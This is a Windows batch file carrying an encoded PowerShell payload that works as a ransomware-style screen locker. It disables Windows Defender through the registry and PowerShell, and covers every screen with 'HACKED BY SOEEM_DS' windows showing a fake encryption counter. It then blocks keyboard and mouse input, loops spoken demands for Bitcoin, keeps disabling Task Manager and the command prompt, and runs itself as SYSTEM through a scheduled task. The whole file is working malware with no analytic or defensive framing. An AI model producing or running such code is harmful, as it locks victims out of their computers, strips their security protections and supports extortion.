@echo off
REM --- Disable AV temporarily ---
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v "DisableAntiSpyware" /t REG_DWORD /d 1 /f >nul 2>&1
powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true" >nul 2>&1

REM --- Encode and execute PowerShell script in user session ---
powershell -Command "$code = @'
`$ErrorActionPreference = 'SilentlyContinue'
Add-Type -AssemblyName System.Windows.Forms, System.Drawing, System.Speech

`$blockerDef = @'
using System;
using System.Runtime.InteropServices;
public class Blocker {
    [DllImport(\"user32.dll\")] public static extern bool BlockInput(bool b);
    [DllImport(\"user32.dll\")] public static extern int ShowCursor(bool s);
    [DllImport(\"kernel32.dll\")] public static extern IntPtr GetConsoleWindow();
    [DllImport(\"user32.dll\")] public static extern bool ShowWindow(IntPtr h, int n);
    [DllImport(\"user32.dll\")] public static extern bool SetWindowPos(IntPtr h, IntPtr i, int x, int y, int cx, int cy, uint f);
}
'@
Add-Type -TypeDefinition `$blockerDef -ReferencedAssemblies 'System.Windows.Forms'

`$console = [Blocker]::GetConsoleWindow()
[Blocker]::ShowWindow(`$console, 0)
[Blocker]::SetWindowPos(`$console, -1, 0, 0, 0, 0, 0x0003)

`$forms = @()
foreach (`$screen in [System.Windows.Forms.Screen]::AllScreens) {
    `$form = New-Object Windows.Forms.Form
    `$form.FormBorderStyle = 'None'
    `$form.WindowState = 'Maximized'
    `$form.TopMost = `$true
    `$form.BackColor = [System.Drawing.Color]::Black
    `$form.KeyPreview = `$true
    `$form.Add_KeyDown({ param(`$sender, `$e) `$e.SuppressKeyPress = `$true })

    `$label = New-Object Windows.Forms.Label
    `$label.Text = '[!] HACKED BY SOEEM_DS [!]`nEMAIL: soeem_ds@exploit.dc`nTIME: ' + (Get-Random -Min 24 -Max 72) + 'h`nENCRYPTION: ' + (Get-Random -Min 30 -Max 90) + '%'
    `$label.ForeColor = [System.Drawing.Color]::Red
    `$label.Font = New-Object System.Drawing.Font('Arial', 24, [System.Drawing.FontStyle]::Bold)
    `$label.Dock = 'Fill'
    `$label.TextAlign = 'MiddleCenter'
    `$form.Controls.Add(`$label)
    `$forms += `$form
}

Start-Job -ScriptBlock {
    Add-Type -AssemblyName System.Speech
    `$voice = New-Object System.Speech.Synthesis.SpeechSynthesizer
    `$voice.Rate = 3
    while (`$true) {
        `$voice.Speak('Hacked by SOEEM DS. Send Bitcoin.')
        Start-Sleep -Milliseconds 6000
    }
}

Start-Job -ScriptBlock {
    Add-Type @'
        using System;
        using System.Runtime.InteropServices;
        public class InputBlocker { [DllImport(\"user32.dll\")] public static extern bool BlockInput(bool b); }
'@ -Language CSharp
    while (`$true) {
        [InputBlocker]::BlockInput(`$true)
        Start-Sleep -Milliseconds 300
        [InputBlocker]::BlockInput(`$false)
        Start-Sleep -Milliseconds 400
    }
}

Start-Job -ScriptBlock {
    while (`$true) {
        reg add \"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\" /v \"DisableTaskMgr\" /t REG_DWORD /d 1 /f 2>`$null
        reg add \"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System\" /v \"DisableCMD\" /t REG_DWORD /d 2 /f 2>`$null
        powercfg -change -standby-timeout-ac 0 2>`$null
        Start-Sleep -Seconds 20
    }
}

foreach (`$form in `$forms) { `$form.Show() }
[System.Windows.Forms.Application]::Run(`$forms[0])
'@

`$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes(`$code))
schtasks /create /tn \"SystemLock\" /tr \"powershell -ExecutionPolicy Bypass -EncodedCommand `$encoded\" /sc once /st 00:00 /ru SYSTEM /f
schtasks /run /tn \"SystemLock\"
"